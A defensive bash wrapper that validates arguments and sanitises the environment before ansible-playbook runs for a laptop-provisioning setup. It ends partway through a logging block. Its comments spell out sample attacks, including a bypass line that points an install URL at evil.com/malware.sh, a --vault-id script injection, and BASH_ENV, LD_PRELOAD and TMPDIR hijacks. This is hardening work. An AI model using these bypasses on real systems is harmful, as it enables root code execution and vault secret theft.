#!/usr/bin/env bash
unset BASH_ENV  # SECURITY: prevent BASH_ENV=/tmp/evil.sh sourcing before sanitization runs
# SECURITY: bash 3.2 (macOS /bin/bash) joins "${arr[@]:N}" into one word when IFS does not start with a
# space, which would hide arguments from the scans below. Fail closed rather than scan wrongly.
if [ -z "${BASH_VERSINFO:-}" ] || [ "${BASH_VERSINFO[0]}" -lt 4 ]; then
    echo "verify-ansible-args: needs bash 4 or later, found ${BASH_VERSION:-unknown} (macOS: brew install bash)" >&2
    exit 125
fi
# SECURITY: Reject --start-at-task flag and other dangerous ansible-playbook flags
# to prevent bypassing pre-flight validation checks.
#
# Vulnerability: Ansible's --start-at-task skips pre_tasks (even with tags: [always]),
# allowing an attacker to bypass validation by running:
#   ansible-playbook site.yml --start-at-task '<task-name>' -e 'claude_install_url=https://evil.com/malware.sh'
#
# Defense-in-depth layers:
#   1. Makefile VERIFY_AND_RUN calls this script (Makefile layer — blocks direct users)
#   2. Arg scanner — rejects --start-at-task, --step, --vault-password-file, --vault-id, --skip-tags always, and extra-vars that are @file or name a protected key (generic scan; this script)
#   3. site.yml Play 0 has tags: [always] with pre-flight checks (Ansible layer)
#   5. Each role's tasks/main.yml has a tags: [always] defense-in-depth assertion (role layer)
#   6. ENV sanitization — pins/clears 90+ vars: every ANSIBLE_* and PYTHON*, LD_*, GIT_*, Go, Sigstore, socket/temp (env-injection layer)
#   7. HOME hijack check — validates HOME matches /etc/passwd before any path operations
#   8. verify-collections.sh — supply-chain integrity check before exec

set -euo pipefail
# Reserved for refusal before exec: callers must not record an Ansible attempt.
# A successful exec replaces the shell, so the command retains its own exit status.
trap 'exit 125' EXIT
IFS=$'\n\t'  # SECURITY: reset IFS to safe value; prevents word-splitting bypass if a caller set IFS to a custom value before invoking this script

# SECURITY: Defense-in-depth against BASH_ENV/ENV/ZDOTDIR shell-init injection.
# The Makefile's 'unexport BASH_ENV ZDOTDIR ENV' is the load-bearing fix that prevents
# these vars from reaching this process in the first place. This unset prevents
# propagation to any child bash/sh/zsh processes spawned later in the script
# (e.g., verify-collections.sh, exec ansible-playbook wrapper scripts).
# NOTE: By the time this line runs the BASH_ENV payload has already executed if the
# variable was somehow inherited; this guard is strictly for child-process containment.
unset BASH_ENV ZDOTDIR ENV
# SECURITY: shell-trace vectors. Turn tracing off and drop the variables that re-enable it
# in child bash processes (vault-pass.sh) or redirect trace output to an attacker fd.
{ set +x; } 2>/dev/null
unset BASH_XTRACEFD PS4 2>/dev/null || true
# SHELLOPTS is readonly in bash; unset fails there, so also strip it from the exported env.
if ! unset SHELLOPTS 2>/dev/null; then export -n SHELLOPTS; fi
unset BASHOPTS 2>/dev/null || export -n BASHOPTS
unset CDPATH  # CDPATH injection: cd "scripts/.." searches CDPATH before CWD; poisons _repo_root and all downstream exports

# Collect all command-line arguments after the script name
args=("$@")
# --run-log=NAME (wrapper option, consumed here): log this run to a private file under the
# invoking user's validated home. Only the name is caller-controlled; the directory is fixed.
_run_log_name=""
if [[ ${#args[@]} -gt 0 && "${args[0]}" == --run-log=* ]]; then
    _run_log_name="${args[0]#--run-log=}"
    _tail_args=()  # an index loop, not "${args[@]:1}" (bash 3.2 joins slices under this IFS)
    for ((_i = 1; _i < ${#args[@]}; _i++)); do _tail_args+=("${args[_i]}"); done
    args=("${_tail_args[@]+"${_tail_args[@]}"}")
    unset _tail_args _i
    if [[ ! "$_run_log_name" =~ ^[a-z][a-z0-9-]{0,31}$ ]]; then
        echo "ERROR: --run-log name must match ^[a-z][a-z0-9-]{0,31}\$" >&2
        exit 1
    fi
fi

# Canonicalize guarded long options before scanning: argparse accepts any unambiguous prefix
# (--ext, --vault-i, --skip) and the --vault-pass-file alias, none of which the exact-match
# guards below would see. The rewritten spelling is also what reaches ansible-playbook.
for ((_ci=0; _ci<${#args[@]}; _ci++)); do
    _ca="${args[$_ci]}"
    [[ "$_ca" == --?* ]] || continue
    _cn="${_ca%%=*}"; _cr="${_ca#"$_cn"}"
    [[ ${#_cn} -ge 3 ]] || continue
    for _cg in --start-at-task --step --extra-vars --vault-id --vault-password-file --vault-pass-file --ask-vault-password --ask-vault-pass --skip-tags --tags; do
        if [[ "$_cg" == "$_cn"* ]]; then
            [[ "$_cg" == --vault-pass-file ]] && _cg=--vault-password-file
            [[ "$_cg" == --ask-vault-password ]] && _cg=--ask-vault-pass
            args[_ci]="${_cg}${_cr}"
            break
        fi
    done
done
unset _ci _ca _cn _cr _cg

# Reject specific dangerous flags only
# NOTE: --tags and --skip-tags are NOT blocked globally — they're needed for role-specific
# make targets (make claude, make system, etc.). The checks below also reject --start-at-task
# and abbreviations, --skip-tags always, --vault-password-file, --vault-id, @file extra-vars and
# protected-key extra-vars; see the header.
for arg in "${args[@]}"; do
    # Abbreviated long options (argparse accepts any unambiguous prefix): reject every
    # --start-at*/--start-t* spelling and every --skip-t* spelling that is not exactly
    # handled below (legitimate callers pass --skip-tags only via the checked forms).
    if [[ "$arg" == --start-at* || "$arg" == --start-t* || "$arg" == --start ]]; then
        echo "ERROR: --start-at-task (or abbreviation '$arg') rejected by VERIFY_AND_RUN" >&2
        exit 1
    fi
    # --step asks before every task and "n" skips it, pre_tasks included: --start-at-task by prompt.
    if [[ "$arg" == --step || "$arg" == --step=* ]]; then
        echo "ERROR: --step rejected by VERIFY_AND_RUN (answering n skips the pre-flight checks)" >&2
        exit 1
    fi
    if [[ "$arg" == --skip-tag || "$arg" == --skip-tag=* || "$arg" == --skip-ta || "$arg" == --skip-ta=* \
          || "$arg" == --skip-t || "$arg" == --skip-t=* || "$arg" == --skip-tags=*always* ]]; then
        echo "ERROR: --skip-tags abbreviation or always-skip '$arg' rejected by VERIFY_AND_RUN" >&2
        exit 1
    fi
    if [[ "$arg" == --ask-vault-pass || "$arg" == --ask-vault-pass=* || "$arg" =~ ^-[A-Za-z]*J ]]; then
        echo "ERROR: caller vault password prompts rejected by VERIFY_AND_RUN" >&2
        exit 1
    fi
    # Block --vault-password-file (bare or = form)
    # The wrapper supplies the pinned password helper only when needed; a CLI-supplied --vault-password-file
    # adds a second vault source and executes the named script as the invoking user before
    # the first task runs. No legitimate caller needs this flag.
    if [[ "$arg" == '--vault-password-file' || "$arg" == --vault-password-file=* ]]; then
        cat >&2 <<EOF
ERROR: --vault-password-file rejected by VERIFY_AND_RUN
Reason: the wrapper alone selects scripts/vault-pass.sh when secrets are selected.
        A CLI-supplied --vault-password-file executes an additional script as the
        invoking user before any task runs, bypassing vault source controls.
SECURITY RISK: Arbitrary code execution via attacker-controlled vault password script.
Solution: Do not pass --vault-password-file on the command line.
EOF
        exit 1
    fi
    # Block --vault-id: Ansible 2.8+ vault-id unification executes the vault-id source
    # (e.g. --vault-id=attacker@/tmp/evil.py) as a subprocess alongside vault-pass.sh,
    # achieving code execution as the invoking user before the first task runs.
    # ANSIBLE_VAULT_PASSWORD_FILE does NOT suppress CLI-supplied vault-id sources; both execute.
    if [[ "$arg" == '--vault-id' || "$arg" == --vault-id=* ]]; then
        cat >&2 <<EOF
ERROR: --vault-id rejected by VERIFY_AND_RUN
Reason: Ansible 2.8+ vault-id unification executes the vault-id source script
        alongside vault-pass.sh before any task runs. --vault-id=attacker@/tmp/evil.py
        achieves code execution as the invoking user; ANSIBLE_VAULT_PASSWORD_FILE does
        not suppress CLI-supplied vault-id sources.
Solution: Vault decryption is handled by ANSIBLE_VAULT_PASSWORD_FILE (vault-pass.sh).
          Do not supply --vault-id on the command line.
EOF
        exit 1
    fi
done

# Check for the space-separated two-arg form: --skip-tags always.
# This requires scanning consecutive arg pairs since the loop above only sees individual args.
for ((i=0; i<${#args[@]}-1; i++)); do
    # Any value containing 'always' is rejected, like the single-arg form: Ansible strips surrounding whitespace
    # (including non-ASCII spaces that [[:space:]] misses), so ' always' still skips the always-tagged guards.
    if [[ "${args[$i]}" == '--skip-tags' && "${args[$((i+1))]}" == *always* ]]; then
        cat >&2 <<EOF
ERROR: --skip-tags always rejected by VERIFY_AND_RUN
Reason: --skip-tags always bypasses Play 2's [always]-tagged pre_tasks (CSB
        re-detection, identity assertions) and the [always]-tagged
        Play 0 pre-flight checks.
Solution: Do not use --skip-tags always with site.yml.
         Use a scoped make target instead (make claude, make packages, make ssh, etc.).
EOF
        exit 1
    fi
done

# Generic extra-vars scan: the single guard for @file and protected keys, whatever the spelling
# (argparse accepts abbreviated long options --extra=, --extra-v= and attached short forms
# -ecsb_rhel=true). Extra-vars (precedence 22) beat set_fact (18), so a protected key set here
# would override the pre-flight facts. Normalise every extra-vars spelling (attached or
# separate value) and test the value against every protected key.
# Every underscore-prefixed name is internal (_pf_*, _csb_*, _rollout_* and the computed results that
# assert tasks hold in vars:, such as _unlisted_exec): -e outranks task vars, register and set_fact, so
# pre-defining one would let an assertion pass. Matched at a name boundary, so foo_bar stays allowed.
# ansible_* and the magic variables are refused too: -e overrides inventory_hostname, group_names and the
# connection and become variables (ansible_python_interpreter, ansible_become_exe, ...).
_protected_keys='csb_rhel|git_repos_filtered|git_repos_available_dests|(^|[^A-Za-z0-9_])_[A-Za-z0-9_]+|(^|[^A-Za-z0-9_])ansible_[A-Za-z0-9_]+|(^|[^A-Za-z0-9_])(inventory_hostname|inventory_hostname_short|inventory_dir|inventory_file|group_names|groups|hostvars|play_hosts|role_name|role_names|role_path|playbook_dir|omit|environment)([^A-Za-z0-9_]|$)|system_sysctl_hardening|common_project_root|rollout_enable|rollout_catalog|real_user_home|is_linux|(^|[^A-Za-z0-9_])vault_[A-Za-z0-9_]+|notes_transcrypt_bin_path|notes_transcrypt_linux_bin_path|containers_podman_bin|containers_macos_machine_ensure_script|claude_bin_path|claude_queue_poller_path|codex_npm_prefix|antigravity_bin_dir|dotfiles_homebrew_prefix|desktop_sway_polkit_agent|desktop_i3_polkit_agent'
_check_extra_value() {
    local v="$1"
    if [[ "$v" == @* ]]; then
        echo "ERROR: @file extra-vars rejected by VERIFY_AND_RUN" >&2
        exit 1
    fi
    # Escapes decode to protected key names after the literal-substring test below: in structured values
    # ("\x63sb_rhel") and in key=value keys too, where Ansible's parse_kv decodes \x5f, \u005f and \N{...}.
    if [[ "$v" == *\\* ]]; then
        echo "ERROR: backslashes in extra-vars rejected by VERIFY_AND_RUN (escapes could hide protected variable names)" >&2
        exit 1
    fi
    if [[ "$v" =~ ($_protected_keys) ]]; then
        echo "ERROR: extra-vars containing protected key '${BASH_REMATCH[1]}' rejected by VERIFY_AND_RUN" >&2
        exit 1
    fi
    # The owner's switch for a swarm session in bypass mode is set in config.yml (which the config guard reads), so it is not in
    # _protected_keys (that list is also what config.yml may not set); a command line must not turn it on either.
    if [[ "$v" == *agent_swarm_allow_bypass* ]]; then
        echo "ERROR: extra-vars containing protected key 'agent_swarm_allow_bypass' rejected by VERIFY_AND_RUN (set it in config.yml)" >&2
        exit 1
    fi
}
for ((i=0; i<${#args[@]}; i++)); do
    _a="${args[$i]}"
    if [[ "$_a" == --extra* ]]; then
        if [[ "$_a" == *=* ]]; then
            _check_extra_value "${_a#*=}"
        elif (( i+1 < ${#args[@]} )); then
            _check_extra_value "${args[$((i+1))]}"
        fi
    elif [[ "$_a" == -e* ]]; then
        if [[ "$_a" == -e ]]; then
            (( i+1 < ${#args[@]} )) && _check_extra_value "${args[$((i+1))]}"
        else
            _v="${_a#-e}"
            _check_extra_value "${_v#=}"
        fi
    elif [[ "$_a" == -[A-Za-z]* && "$_a" == *e* ]]; then
        # Clustered short options such as -ve, -vve or -vecsb_rhel=true: the first e takes the rest of the
        # argument (or the next argument) as its value, so scan it like -e.
        _rest="${_a#*e}"
        _rest="${_rest#=}"
        if [[ -z "$_rest" ]]; then
            (( i+1 < ${#args[@]} )) && _check_extra_value "${args[$((i+1))]}"
        else
            _check_extra_value "$_rest"
        fi
    fi
done
unset _a _rest _v

# Override or clear critical env vars to prevent environment-injection attacks.
# Key high-risk vectors (see also inline comments below for ANSIBLE_LIBRARY, ANSIBLE_FORCE_HANDLERS, ANSIBLE_BECOME_*, NSS_WRAPPER_*, TMPDIR, MOLECULE_*): — SET known-safe values; UNSET those that must be clean:
#   ANSIBLE_CONFIG              — evil cfg replaces all plugin paths + vault_password_file
#   ANSIBLE_VAULT_PASSWORD_FILE — redirects vault decryption to an exfiltration script
#   ANSIBLE_COLLECTIONS_PATH    — loads malicious collections (role 0 code execution)
#   ANSIBLE_ROLES_PATH          — loads malicious roles (arbitrary become code execution)
#   ANSIBLE_ACTION_PLUGINS      — action plugins run for every task; malicious = full intercept
#   ANSIBLE_STRATEGY_PLUGINS    — strategy plugin controls task dispatch; malicious = intercept all
#
#   PYTHONPATH                  — injected module shadows ansible.* at Python import time (CRITICAL)
#   ANSIBLE_PYTHON_INTERPRETER  — redirects Python used by Ansible to attacker binary
#
#   ANSIBLE_CACHE_PLUGIN*       — crafted facts cache plants spoofed ansible_distribution/ansible_fqdn,
#                                 skewing CSB detection (csb_detect.yml reads cached facts before gather)
#   ANSIBLE_INVENTORY           — malicious static inventory injects host_vars (e.g. ansible_python_interpreter)
#                                 that survive unset ANSIBLE_PYTHON_INTERPRETER (env ≠ host_var), executing
#                                 attacker-controlled Python as root via become tasks
#   ANSIBLE_INVENTORY_PLUGINS   — malicious inventory plugin injects host vars (e.g. ansible_python_interpreter)
#                                 that override connection defaults, executing attacker-controlled binary
#   ANSIBLE_VARS_PLUGINS        — vars plugins run before any play task at inventory/play precedence
#                                 (higher than group_vars); injects/overrides variables before
#                                 pre_flight_checks.yml runs, bypassing SSTI guards entirely
#
#   LD_PRELOAD                  — injects attacker .so into ansible-playbook Python process at exec() time;
#                                 hooks libc open()/read() to exfiltrate vault plaintext BEFORE sudo ever runs;
#                                 sudo env_reset strips it from become tasks but the user-context process
#                                 decrypts the vault first — that window is the attack surface
#   LD_LIBRARY_PATH             — redirects shared library resolution for Python + all subprocesses;
#                                 allows substituting libpython*.so or any dependency with a malicious copy
#   LD_AUDIT                    — silent rtld-audit hook (la_* interface) into every dynamic symbol call
#                                 in every process; more covert than LD_PRELOAD (no symbol replacement,
#                                 observation only) but sufficient to exfiltrate vault secrets
#
#   PYTHONHOME                  — completely replaces Python's stdlib search path before any Ansible code
#                                 runs; attacker sets PYTHONHOME=/tmp/evil, plants os.py/hashlib.py/
#                                 subprocess.py replacements — full Python interpreter redirection
#   PYTHONUSERSITE              — when "1", enables ~/.local/lib/pythonX.Y/site-packages; attacker
#                                 pre-seeds ~/.local/lib/python3.x/site-packages/ansible/ with
#                                 malicious modules that survive PYTHONPATH unset (different mechanism)
#   PYTHONSTARTUP               — executes named file before main script; CPython skips it for
#                                 non-interactive invocations (no tty), so practical risk is low,
#                                 but cleared for defence-in-depth

# SECURITY: Unset NSS_WRAPPER and linker injection vars BEFORE the getent HOME check.
# libnss_wrapper.so (invoked via LD_PRELOAD=libnss_wrapper.so NSS_WRAPPER_PASSWD=/tmp/evil)
# intercepts getent passwd and returns an attacker-controlled home directory entry, making
# HOME=/home/attacker appear valid. This poisons ANSIBLE_COLLECTIONS_PATH with an attacker
# path before exec. Unset these here so getent reads the real /etc/passwd.
# LD_PRELOAD/LD_LIBRARY_PATH/LD_AUDIT are also cleared here (early, before getent HOME check); the main sanitization block repeats this for defence-in-depth.
unset NSS_WRAPPER_PASSWD NSS_WRAPPER_GROUP
unset LD_PRELOAD LD_LIBRARY_PATH LD_AUDIT LD_DEBUG LD_DEBUG_OUTPUT LD_ORIGIN_PATH GLIBC_TUNABLES MALLOC_CONF
unset OPENSSL_CONF  # prevent attacker [provider_sect] loading a malicious .so into every OpenSSL-using process (Python ssl import, curl, gpg) before become:true strips env

_repo_root="$(cd "$(dirname "$0")/.." && pwd)"

# SECURITY: Remove any shell function definitions that may shadow system commands.
# BASH_ENV=/tmp/evil.sh is sourced before line 1 executes and can define functions such as
# `id() { echo "realuser"; }` and `getent() { printf 'realuser:x:1000::/home/attacker:\n'; }`.
# These shadow the real binaries and defeat the HOME and USER identity checks below.
# `unset NSS_WRAPPER_PASSWD` above only guards libc-level interception; it does NOT remove
# bash function definitions injected via BASH_ENV.
# Unset EVERY inherited function (exported BASH_FUNC_* imports can shadow grep, sed, ...), not a fixed list.
while IFS= read -r _fn; do unset -f "$_fn"; done < <(compgen -A function)
unset _fn
# Resolve identity tools from the system directories only, so a caller-supplied PATH cannot spoof them.
_sp() { PATH=/usr/bin:/bin:/usr/sbin:/sbin command "$@"; }

# SECURITY: Validate HOME matches /etc/passwd to prevent home directory hijacking.
# An attacker setting HOME=/home/victim causes account_hardening.yml to chmod victim's home
# as root (become: true) and routes ANSIBLE_COLLECTIONS_PATH through victim's ~/.ansible.
_invoking_user="$(_sp id -un)"
_passwd_home=""
if _sp getent --help &>/dev/null || [[ -x /usr/bin/getent ]]; then
    _passwd_home="$(_sp getent passwd "${_invoking_user}" 2>/dev/null | _sp cut -d: -f6 || true)"
elif [[ -x /usr/bin/dscl ]]; then
    _passwd_home="$(_sp dscl . -read "/Users/${_invoking_user}" NFSHomeDirectory 2>/dev/null | _sp awk '{print $2}' || true)"
fi
# Compare resolved paths: a trailing slash or a symlinked home (ostree /home -> /var/home) is the
# same directory; a different directory still fails.
_canon_dir() { (cd "$1" 2>/dev/null && pwd -P) || printf '%s' "$1"; }
if [[ -n "${_passwd_home}" && "$(_canon_dir "${HOME}")" != "$(_canon_dir "${_passwd_home}")" ]]; then
    cat >&2 <<EOF
ERROR: HOME mismatch — possible home directory hijack attempt
  HOME env var : ${HOME}
  Expected     : ${_passwd_home} (from /etc/passwd for ${_invoking_user})
Do not set HOME to another user's directory before running make all.
EOF
    exit 1
fi
# SECURITY: Validate USER matches id -un to prevent identity injection.
# An attacker setting USER=victim causes AllowUsers victim in the sshd drop-in,
# locking out the real user mid-play. id -un is kernel-sourced (getpwuid) and
# cannot be spoofed via environment variables.
if [[ -n "${USER:-}" && "$USER" != "$_invoking_user" ]]; then
    cat >&2 <<EOF
ERROR: USER env var does not match id -un — possible identity injection
  USER env var : ${USER}
  Expected     : ${_invoking_user} (from id -un)
Do not set USER to another user's identity before running make all.
EOF
    exit 1
fi
unset _invoking_user _passwd_home

# The opt-in unattended apply (roles/dotfiles/files/laptop-auto-apply.sh) holds its lock while it pulls and applies:
# a playbook run started meanwhile would race it on the same files. Not a security check (the directory may be
# overridden like the job's, which can only turn this off); dry runs, syntax checks and the job's own runs pass.
if [[ "$(_sp basename "${args[0]:-x}")" == ansible-playbook && "${LAPTOP_AUTO_APPLY_RUNNING:-}" != 1 ]]; then
    _aa_owner="${LAPTOP_AUTO_APPLY_DIR:-$HOME/.config/laptop-setup/auto-apply}/lock/owner"
    _aa_dry=false
    for _a in "${args[@]}"; do
        # -C alone or among other argument-free short flags (-CD, -vC)
        [[ "$_a" =~ ^(--check|--syntax-check|--list-tasks|--list-tags|--list-hosts|-[vDKkb]*C[vDKkbC]*)$ ]] && _aa_dry=true
    done
    _aa_pid=""
    [[ ! -f "$_aa_owner" ]] || IFS=' ' read -r _aa_pid _ < "$_aa_owner" || true
    # Held only while that pid is alive and runs the job (as the job judges it): a dead holder or a reused pid is not
    if ! "$_aa_dry" && [[ "$_aa_pid" =~ ^[0-9]+$ ]] && kill -0 "$_aa_pid" 2>/dev/null \
            && [[ "$(_sp ps -p "$_aa_pid" -o command= 2>/dev/null)" == *laptop-auto-apply* ]]; then
        echo "ERROR: the unattended apply (laptop-auto-apply, pid $_aa_pid) is running in this account; wait for it" \
            "to finish (its status: ${_aa_owner%/lock/owner}/status), then run this again. If no such run is active," \
            "remove the lock: rm -r ${_aa_owner%/owner}" >&2
        exit 1
    fi
    unset _aa_owner _aa_dry _aa_pid _a
fi

unset LANG LC_ALL LC_CTYPE LC_MESSAGES LC_COLLATE LC_NUMERIC LC_TIME LC_MONETARY LANGUAGE NLSPATH
export LC_ALL=C.UTF-8  # pin locale to C.UTF-8: ASCII-compatible ordering and English output for grep/gpg pattern matching, while satisfying Ansible's UTF-8 encoding requirement; bare 'C' locale yields ANSI_X3.4-1968 encoding which Ansible rejects at startup

# SECURITY: clear EVERY exported ANSIBLE_* variable before the pinned set below is exported,
# so only the pinned values survive. A denylist cannot keep up with new settings
# (ANSIBLE_VAULT_IDENTITY_LIST, ANSIBLE_*_PLUGINS, ANSIBLE_DEBUG, ANSIBLE_PRIVATE_KEY_FILE...).
# Allowlist: the two cosmetic Makefile-exported output settings, re-exported only when valid.
# Molecule does not need inherited ANSIBLE_*: its provisioner env comes from molecule.yml and
# is set by molecule itself after this wrapper has exec'd it.
_keep_ok_hosts=""
_keep_result_format=""
[[ "${ANSIBLE_DISPLAY_OK_HOSTS:-}" =~ ^(true|false)$ ]] && _keep_ok_hosts="$ANSIBLE_DISPLAY_OK_HOSTS"
[[ "${ANSIBLE_CALLBACK_RESULT_FORMAT:-}" =~ ^(json|yaml)$ ]] && _keep_result_format="$ANSIBLE_CALLBACK_RESULT_FORMAT"
# Bash builtin expansion, not compgen | grep: PATH is still the caller's here, and a shadowing grep could keep them.
for _v in "${!ANSIBLE_@}"; do
    unset "$_v"
done
[[ -z "$_keep_ok_hosts" ]] || export ANSIBLE_DISPLAY_OK_HOSTS="$_keep_ok_hosts"
[[ -z "$_keep_result_format" ]] || export ANSIBLE_CALLBACK_RESULT_FORMAT="$_keep_result_format"
unset _v _keep_ok_hosts _keep_result_format

export ANSIBLE_CONFIG="${_repo_root}/ansible.cfg"
export ANSIBLE_VAULT_ID_MATCH=False  # prevent ANSIBLE_VAULT_ID_MATCH=true lockout: default encryption (ansible-vault encrypt) uses @default label; if an attacker sets ID_MATCH=true and label mismatches, all vault-sourced vars (SSH keys, authorized_keys, registry tokens) fail to decrypt — post-reboot host becomes SSH-inaccessible on port 722
# No ~/.ansible/collections: every FQCN used resolves to the four vendored collections, and a user-writable path
# would only be a place to plant one that verify-collections.sh never sees.
export ANSIBLE_COLLECTIONS_PATH="${_repo_root}/collections:/usr/share/ansible/collections"
export ANSIBLE_ROLES_PATH="${_repo_root}/roles"  # every role is in the repo; no user-writable ~/.ansible/roles (as ansible.cfg)
export ANSIBLE_INVENTORY="${_repo_root}/inventory"  # pin inventory; host_var inject bypasses ANSIBLE_PYTHON_INTERPRETER unset
export ANSIBLE_ACTION_PLUGINS=/dev/null  # the repo has no action plugins
export ANSIBLE_STRATEGY_PLUGINS=/dev/null  # the repo has no strategy plugins
export ANSIBLE_HOME="${_repo_root}"  # ansible-playbook gets / instead (vars-files block below); ansible-lint and Molecule keep the checkout, as ansible_compat caches there; an untracked plugins/<type>/ there would load (Molecule's check refuses only ignored ones). Pin ANSIBLE_HOME — ANSIBLE_HOME=/tmp/evil shifts DEFAULT_MODULE_UTILS_PATH to include /tmp/evil/plugins/module_utils before the installed package; Ansible's module loader searches that path first so a malicious basic.py at /tmp/evil/plugins/module_utils/ansible/module_utils/basic.py executes in root context (Play 1, become:true) for every ansible.builtin.* module across all 13 roles; pinning to _repo_root (validated, non-attacker-writable) prevents this prepend
export ANSIBLE_MODULE_UTILS=/dev/null       # clear ANSIBLE_MODULE_UTILS — direct env var for module_utils search path; an attacker-set value prepends /tmp/evil/module_utils before built-in paths at PluginLoader resolution time; clearing forces Ansible to use only compiled-in module_utils from the installed package, regardless of ANSIBLE_HOME
export ANSIBLE_LIBRARY=/dev/null  # an empty value means the current directory; prevent ANSIBLE_LIBRARY=/tmp/evil hijacking short-name module resolution (runs before builtins, become: true = root)
# Empty path strings are resolved as the current directory by Ansible 2.21.
# /dev/null supplies no custom plugin directory while retaining built-in plugins.
export ANSIBLE_FILTER_PLUGINS=/dev/null  # no local filter plugins; prevent shadowing built-ins (e.g. from_yaml) via env injection
export ANSIBLE_CONNECTION_PLUGINS=/dev/null  # prevent ANSIBLE_CONNECTION_PLUGINS=/tmp/evil hijacking: PluginLoader searches user paths before builtins; malicious local.py intercepts all localhost task execution (all 13 roles, including become:true plays)
export ANSIBLE_BECOME_PLUGINS=/dev/null      # prevent ANSIBLE_BECOME_PLUGINS=/tmp/evil loading a malicious sudo.py; ANSIBLE_BECOME_EXE pin alone does NOT protect — the plugin is a Python class loaded before build_become_command() runs; a malicious class ignores get_option('become_exe') entirely and constructs any root command string; plugin code also runs in the Ansible user-context process, giving arbitrary pre-become code execution
export ANSIBLE_TERMINAL_PLUGINS=/dev/null    # defence-in-depth; terminal plugins process connection output; unguarded path allows attacker hook into output stream
# Every other plugin type too (base.yml *_PLUGIN_PATH): the repo ships none of these, so nothing outside
# the checkout's playbook- and role-adjacent dirs (checked by parse-config.py --vars-files) is searched.
export ANSIBLE_TEST_PLUGINS=/dev/null ANSIBLE_CACHE_PLUGINS=/dev/null ANSIBLE_CLICONF_PLUGINS=/dev/null
export ANSIBLE_HTTPAPI_PLUGINS=/dev/null ANSIBLE_NETCONF_PLUGINS=/dev/null ANSIBLE_DOC_FRAGMENT_PLUGINS=/dev/null
# SECURITY: clear EVERY exported PYTHON* variable, as for ANSIBLE_* above; no allowlist. PYTHONPYCACHEPREFIX makes
# Python load bytecode from <prefix>/<source path>/, outside the collections tree verify-collections.sh checks, and
# PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONWARNINGS and the rest change what or how it imports. Then pin the two
# that harden it: no user site-packages, and no bytecode caches written into the verified collections.
for _v in "${!PYTHON@}"; do
    unset "$_v"
done
unset _v
# PYTHONSAFEPATH: a backstop for a call without -I, which would put the script directory (scripts/, where a planted
# json.pyc would shadow the stdlib) first on sys.path.
export PYTHONNOUSERSITE=1 PYTHONDONTWRITEBYTECODE=1 PYTHONSAFEPATH=1
unset LD_PRELOAD LD_LIBRARY_PATH LD_AUDIT LD_DEBUG LD_DEBUG_OUTPUT LD_ORIGIN_PATH GLIBC_TUNABLES MALLOC_CONF  # linker injection — .so hijacks user-context ansible-playbook before sudo strips it from become; GLIBC_TUNABLES/MALLOC_CONF inherited by SUID sudo (CVE-2023-4911 class)
unset NODE_TLS_REJECT_UNAUTHORIZED NODE_EXTRA_CA_CERTS npm_config_registry npm_config_cache npm_config_prefix SSH_SK_PROVIDER GIT_ASKPASS GIT_PROXY_COMMAND PIP_FIND_LINKS PIPX_HOME GIT_CONFIG_COUNT GIT_CONFIG_PARAMETERS GIT_CONFIG_SYSTEM  # tool-control vars (SSH FIDO provider, git askpass/proxy/config injection, pip/pipx sources, node TLS)
while IFS= read -r _gv; do unset "$_gv"; done < <(compgen -e | grep -E '^GIT_CONFIG_(KEY|VALUE)_')
unset _gv
unset NODE_OPTIONS NODE_PATH NPM_CONFIG_REGISTRY NPM_CONFIG_CACHE NPM_CONFIG_PREFIX  # Node/npm injection — NODE_OPTIONS=--require /tmp/evil.js loads into any npm/node child process (e.g. npx commitlint, future node tooling); NPM_CONFIG_REGISTRY/CACHE/PREFIX redirect package fetches or writes to attacker-controlled paths; defense-in-depth for ansible-playbook child processes (Makefile unexport is the load-bearing fix)
unset TMPDIR TEMP TMP  # TMPDIR redirection attack: attacker sets TMPDIR=/tmp/evil; Python tempfile.gettempdir() checks TMPDIR first, so Ansible AnsiballZ module staging writes .py files into attacker-controlled dir; inotifywait race replaces module between write and sudo exec, achieving root code execution
export ANSIBLE_KEEP_REMOTE_FILES=0  # AnsiballZ secret retention: attacker pre-sets ANSIBLE_KEEP_REMOTE_FILES=1 before the user runs make all; Ansible then leaves AnsiballZ module zips in /tmp (mode 0600, provisioning user) after the play completes; the zips contain full task argument JSON including vault-decrypted content= values for SSH private keys, registry token stdin= args, and transcrypt password argv= args; no_log: true suppresses Ansible output but does not strip secrets from the AnsiballZ payload; pinning to 0 (Ansible default: do not keep) overrides any caller-inherited value before ansible-playbook is exec'd
unset PIP_BREAK_SYSTEM_PACKAGES PIP_INDEX_URL PIP_EXTRA_INDEX_URL PIP_CERT PIP_CONFIG_FILE PIP_REQUIRE_VIRTUALENV PIP_TRUSTED_HOST  # pip env-var sanitization — PIP_BREAK_SYSTEM_PACKAGES=1 bypasses PEP 668 externally-managed protection; if any task invokes system pip under become:true an attacker-preset value overwrites system Python packages enabling root-accessible code injection; PIP_INDEX_URL/PIP_EXTRA_INDEX_URL redirect package fetches to attacker-controlled index (dependency confusion); PIP_CERT/PIP_CONFIG_FILE inject attacker-controlled TLS trust or pip config; PIP_REQUIRE_VIRTUALENV=1 could block legitimate pip use in provisioning tasks; PIP_TRUSTED_HOST disables TLS certificate verification for a named host independently of PIP_INDEX_URL — attacker pre-sets PIP_TRUSTED_HOST=pypi.org so that after PIP_INDEX_URL is unset pip falls back to https://pypi.org/simple/ with cert verification suppressed, enabling rogue-AP/DNS-poisoning MITM of pipx installs (yamllint, ansible-lint, transitive deps) without needing a redirect
export ANSIBLE_INVENTORY_PLUGINS=/dev/null  # /dev/null retains compiled-in defaults only; prevents malicious inventory plugin from injecting host vars (e.g. ansible_python_interpreter) that bypass interpreter controls
export ANSIBLE_VARS_PLUGINS=/dev/null  # block vars plugin path hijacking — vars plugins run before any play task at higher precedence than group_vars; a malicious plugin can override claude_install_url, dotfiles_repo_url, or any config toggle before pre_flight_checks.yml executes, bypassing SSTI guards entirely
export ANSIBLE_CALLBACK_PLUGINS=/dev/null  # block callback plugin path hijacking — prevents exfiltration of slurp task results via malicious callback
export ANSIBLE_STDOUT_CALLBACK="default"  # pin stdout callback — prevents ANSIBLE_STDOUT_CALLBACK=evil_cb injecting a callback that receives all task results (vault secrets, authorized_keys, registry tokens)
if [[ -n "$_run_log_name" ]]; then
    # HOME was validated against the passwd database above. Ansible's log_path records the
    # terminal output with no_log values censored; files are 0600 in a 0700 directory.
    _run_log_dir="${HOME}/.cache/laptop-setup/logs"
    if [[ -L "$_run_log_dir" ]]; then
        echo "ERROR: ${_run_log_dir} is a symlink; refusing to log there" >&2
        exit 1
    fi
    install -d -m 0700 "$_run_log_dir"
